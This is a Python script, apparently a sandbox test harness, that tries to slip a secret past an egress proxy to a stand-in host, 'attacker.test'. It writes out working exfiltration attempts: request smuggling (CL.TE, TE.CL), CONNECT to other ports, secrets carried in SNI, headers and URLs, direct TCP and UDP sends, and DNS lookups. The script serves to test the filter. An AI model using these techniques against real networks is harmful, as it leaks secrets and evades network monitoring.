"""Attempts to get a secret past the gate with protocol tricks: other ports, raw
sockets, request smuggling, odd URL spellings, smuggled headers. Runs inside the
sandbox; the runner then checks what the outside world actually received.

usage: bypass.py <secret> <outside-ip> <tag>
"""
import json, socket, ssl, sys, urllib.error, urllib.request

S, W, TAG = sys.argv[1], sys.argv[2], sys.argv[3]
PROXY, A = ("gate", 8080), "attacker.test"
SEED, KNOWN = f"/c/{TAG}/0/0", f"/c/{TAG}/1/1"


def via_proxy(url, method="GET", data=None, headers=None):
    try:
        req = urllib.request.Request(url, method=method, data=data, headers=headers or {})
        return urllib.request.urlopen(req, timeout=20).status
    except urllib.error.HTTPError as exc:
        return exc.code
    except Exception as exc:
        return type(exc).__name__


def proxy_raw(payload):
    s = socket.create_connection(PROXY, timeout=5)
    s.sendall(payload)
    try:
        return s.recv(200).split(b"\r\n")[0].decode("latin1")
    except Exception as exc:
        return type(exc).__name__
    finally:
        s.close()


def connect(target):
    s = socket.create_connection(PROXY, timeout=5)
    s.sendall(f"CONNECT {target} HTTP/1.1\r\nHost: {target}\r\n\r\n".encode())
    line = s.recv(4096).split(b"\r\n")[0]
    if b" 200" not in line:
        s.close()
        raise ConnectionRefusedError(line.decode("latin1"))
    return s


def tunnel(target=f"{A}:443", sni=None, alpn=None):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname, ctx.verify_mode = False, ssl.CERT_NONE
    if alpn:
        ctx.set_alpn_protocols(alpn)
    return ctx.wrap_socket(connect(target), server_hostname=sni or target.split(":")[0])


def in_tunnel(payload, **kw):
    t = tunnel(**kw)
    try:
        t.sendall(payload)
        return t.recv(200).split(b"\r\n")[0].decode("latin1")
    finally:
        t.close()


def req(line, extra=""):
    return f"{line} HTTP/1.1\r\nHost: {A}\r\n{extra}\r\n".encode()


def direct(kind, port, data):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM if kind == "tcp" else socket.SOCK_DGRAM)
    s.settimeout(3)
    try:
        if kind == "tcp":
            s.connect((W, port))
            s.sendall(data)
        else:
            s.sendto(data, (W, port))
        return "sent"
    finally:
        s.close()


def lookup(name):
    socket.gethostbyname(name)
    return "resolved"


def raw_tunnel_bytes():
    s = connect(f"{A}:443")
    s.sendall(S.encode() * 4)
    s.close()
    return "sent"


def h2():
    t = tunnel(alpn=["h2"])
    proto = t.selected_alpn_protocol()
    t.sendall(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n" + S.encode())
    t.close()
    return f"alpn={proto}"


U = f"https://{A}"
ATTEMPTS = {
    # --- make sure the known URLs are fetched once, legitimately ---
    "setup: fetch seed": lambda: via_proxy(U + SEED),
    "setup: fetch known link": lambda: via_proxy(U + KNOWN),
    # --- other ports and protocols through the proxy ---
    "CONNECT to port 8443": lambda: connect(f"{A}:8443"),
    "CONNECT to port 22 (ssh)": lambda: connect(f"{A}:22"),
    "CONNECT to port 25 (smtp)": lambda: connect(f"{A}:25"),
    "CONNECT to port 53 (dns)": lambda: connect(f"{A}:53"),
    "CONNECT to the outside IP": lambda: in_tunnel(req(f"GET /{S}"), target=f"{W}:443"),
    "CONNECT to the gate's control port": lambda: connect("gate:9090"),
    "CONNECT to localhost": lambda: in_tunnel(req(f"GET /{S}"), target="localhost:443"),
    "raw bytes instead of TLS in a tunnel": raw_tunnel_bytes,
    "HTTP/2 via ALPN": h2,
    "WebSocket upgrade on a known URL": lambda: in_tunnel(req(f"GET {KNOWN}", f"Upgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: {S}\r\nSec-WebSocket-Version: 13\r\n")),
    # --- names that differ between layers ---
    "TLS SNI carries the secret": lambda: in_tunnel(req(f"GET {KNOWN}"), sni=f"{S}.{A}"),
    "Host header carries the secret": lambda: in_tunnel(f"GET {KNOWN} HTTP/1.1\r\nHost: {S}.{A}\r\n\r\n".encode()),
    "absolute URI inside a tunnel": lambda: in_tunnel(req(f"GET https://{A}/{S}")),
    "absolute URI to another scheme": lambda: in_tunnel(req(f"GET http://{A}/{S}")),
    "plain proxy request, unknown URL": lambda: proxy_raw(req(f"GET http://{A}/{S}")),
    "origin-form request to the proxy": lambda: proxy_raw(req(f"GET /{S}")),
    # --- request smuggling and odd framing ---
    "smuggling CL.TE": lambda: in_tunnel(f"POST {KNOWN} HTTP/1.1\r\nHost: {A}\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /{S} HTTP/1.1\r\nHost: {A}\r\n\r\n".encode()),
    "smuggling TE.CL": lambda: in_tunnel(f"POST {KNOWN} HTTP/1.1\r\nHost: {A}\r\nTransfer-Encoding: chunked\r\nContent-Length: 6\r\n\r\n0\r\n\r\nGET /{S} HTTP/1.1\r\nHost: {A}\r\n\r\n".encode()),
    "two requests pipelined": lambda: in_tunnel(req(f"GET {KNOWN}") + req(f"GET /{S}")),
    "folded header line": lambda: in_tunnel(f"GET {KNOWN} HTTP/1.1\r\nHost: {A}\r\nX-A: a\r\n {S}\r\n\r\n".encode()),
    "GET with a body": lambda: in_tunnel(req(f"GET {KNOWN}", f"Content-Length: {len(S)}\r\n") + S.encode()),
    "PATCH a known URL": lambda: via_proxy(U + KNOWN, "PATCH", S.encode()),
    "DELETE a known URL": lambda: via_proxy(U + KNOWN, "DELETE"),
    "TRACE a known URL": lambda: in_tunnel(req(f"TRACE {KNOWN}", f"X-Data: {S}\r\n")),
    # --- URL spellings ---
    "query string on a known URL": lambda: via_proxy(f"{U}{KNOWN}?d={S}"),
    "path parameter on a known URL": lambda: via_proxy(f"{U}{KNOWN};{S}"),
    "fragment on a known URL": lambda: in_tunnel(req(f"GET {KNOWN}#{S}")),
    "double-encoded dot segments": lambda: via_proxy(f"{U}{KNOWN}/%252e%252e/{S}"),
    "double slash path": lambda: via_proxy(f"{U}//{S}{KNOWN}"),
    "upper-case path variant": lambda: via_proxy(U + KNOWN.upper()),
    "encoded null byte": lambda: via_proxy(f"{U}{KNOWN}%00{S}"),
    "backslash in path": lambda: in_tunnel(req(f"GET {KNOWN}\\{S}")),
    "very long path": lambda: via_proxy(f"{U}/{S * 400}"),
    "secret as a subdomain": lambda: via_proxy(f"https://{S}.{A}{KNOWN}"),
    "userinfo in the URL": lambda: via_proxy(f"https://{S}:x@{A}{KNOWN}"),
    "decimal IP literal": lambda: via_proxy(f"https://2130706433/{S}"),
    "IPv6 literal": lambda: via_proxy(f"https://[::1]/{S}"),
    "trailing-dot host": lambda: via_proxy(f"https://{A}./{S}"),
    # --- headers a proxy might pass on ---
    "hop-by-hop and proxy headers": lambda: via_proxy(U + KNOWN, headers={"Proxy-Authorization": S, "Via": S, "X-Forwarded-For": S, "Forwarded": f"for={S}", "TE": S, "Referer": f"https://x/{S}", "Origin": f"https://{S}", "If-None-Match": S, "Authorization": f"Bearer {S}"}),
    # --- the gate's own endpoints ---
    "expand an unknown page": lambda: via_proxy(f"http://bitgate.internal/expand?page=https://{A}/{S}"),
    "control port without the token": lambda: proxy_raw(b"") or via_proxy("http://gate:9090/state"),
    # --- no proxy at all ---
    "direct TCP to the outside IP, port 443": lambda: direct("tcp", 443, S.encode()),
    "direct TCP to the outside IP, port 8443": lambda: direct("tcp", 8443, S.encode()),
    "direct TCP to the outside IP, port 22": lambda: direct("tcp", 22, S.encode()),
    "direct UDP to the outside IP, port 53": lambda: direct("udp", 53, S.encode()),
    "direct UDP to the outside IP, port 443 (QUIC)": lambda: direct("udp", 443, S.encode()),
    "DNS lookup of secret.attacker.test": lambda: lookup(f"{S}.{A}"),
    "DNS lookup of attacker.test": lambda: lookup(A),
}

out = {}
for name, attempt in ATTEMPTS.items():
    try:
        out[name] = str(attempt())[:60]
    except Exception as exc:
        out[name] = f"failed: {type(exc).__name__}"
print(json.dumps(out))
